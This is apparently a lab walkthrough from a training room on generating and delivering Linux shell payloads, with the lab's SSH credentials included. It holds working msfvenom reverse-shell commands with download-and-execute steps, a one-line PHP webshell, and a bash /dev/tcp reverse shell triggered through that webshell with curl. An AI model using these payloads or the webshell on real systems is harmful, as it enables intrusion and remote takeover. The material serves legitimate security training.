---
title: Shell payload generation for linux
subtitle: "Shell Payload Generation & Delivery : Task 6"
---
For this task, we will continue using the target VM started in Task 2. If it's no longer running, start it again using the Start Machine button. SSH in using credentials:

Credentials

Username: shell

Password: TryH4ckM3!

IP address: 10.48.165.111

Connection via SSH: ssh [shell@10.48.165.111](mailto:shell@10.48.165.111)

you would need one attacker machine and one victim, victim should open a simple webserver for webshell uploads.

The web server for webshell uploads is accessible at [http://10.48.165.111](http://10.48.165.111).

![image.png](/assets/images/image-12.png)

Start a netcat listener before each exercise where we are catching a shell: nc -lvnp 4444

Exercises

1\. Stageless ELF Reverse Shell

Generate a stageless Linux ELF reverse shell with msfvenom and transfer it to the Linux machine using Python's HTTP server. SSH in, download the payload, make it executable, and run it. Catch the connection with netcat.

Generate ELF

```
attacker@tryhackme:~$ msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.48.104.32 LPORT=4444 -f elf -o shell.elf

attacker@tryhackme:~$ python3 -m http.server 8000
```

On the target machine:

Execute ELF

```
shell@target:~$ wget http://10.48.104.32:8000/shell.elf -O /tmp/shell.elf

shell@target:~$ chmod +x /tmp/shell.elf && /tmp/shell.elf
```

2\. Staged Linux Reverse Shell via multi/handler

Generate a staged Linux reverse shell with msfvenom and serve it over HTTP:

Execute ELF

```
attacker@tryhackme:~$ msfvenom -p linux/x64/shell/reverse_tcp LHOST=10.48.104.32 LPORT=4444 -f elf -o staged_shell.elf

attacker@tryhackme:~$ python3 -m http.server 8000
```

Then set up multi/handler in Metasploit:

```
attacker@tryhackme:~$ sudo msfconsole

msf6 > use multi/handler

msf6 exploit(multi/handler) > set PAYLOAD linux/x64/shell/reverse_tcp

msf6 exploit(multi/handler) > set LHOST 10.48.104.32

msf6 exploit(multi/handler) > set LPORT 4444

msf6 exploit(multi/handler) > exploit -j
```

On the target machine, download and execute the payload:

Execute Payload

```
shell@target:~$ wget http://10.48.104.32:8000/staged_shell.elf -O /tmp/staged_shell.elf

shell@target:~$ chmod +x /tmp/staged_shell.elf && /tmp/staged_shell.elf
```

The Sending stage message in the Metasploit console confirms the two-phase handshake is working.

3\. PHP Webshell on Linux

On the AttackBox or Kali, create the webshell file using a text editor:

shell.php

```
attacker@tryhackme:~$ nano shell.php
```

Paste the following into the file and save it:

```
<?php echo "<pre>" . shell_exec($_GET["cmd"]) . "</pre>"; ?>
```

Navigate to [http://10.48.165.111](http://10.48.165.111) and upload shell.php using the upload form. Once uploaded, test command execution in the browser:

[http://10.48.165.111/uploads/shell.php?cmd=whoami](http://10.48.165.111/uploads/shell.php?cmd=whoami)

[http://10.48.165.111/uploads/shell.php?cmd=id](http://10.48.165.111/uploads/shell.php?cmd=id)

![image.png](/assets/images/image-11.png)

4\. Reverse Shell via Webshell

First, make sure the netcat listener is running on the AttackBox:

Netcat Listener

`attacker@tryhackme:~$ nc -lvnp 4444`

From the PHP webshell on the Linux machine, trigger a bash reverse shell back to our listener. Pass the command through curl, which handles URL encoding automatically.

`curl -G "http://10.48.165.111/uploads/shell.php" --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.48.104.32/4444 0>&1'"`

Flags explained:

`-G: Sends the data as a GET request query string rather than a POST body`

`--data-urlencode "cmd=...": URL-encodes the value and appends it to the URL as ?cmd=...`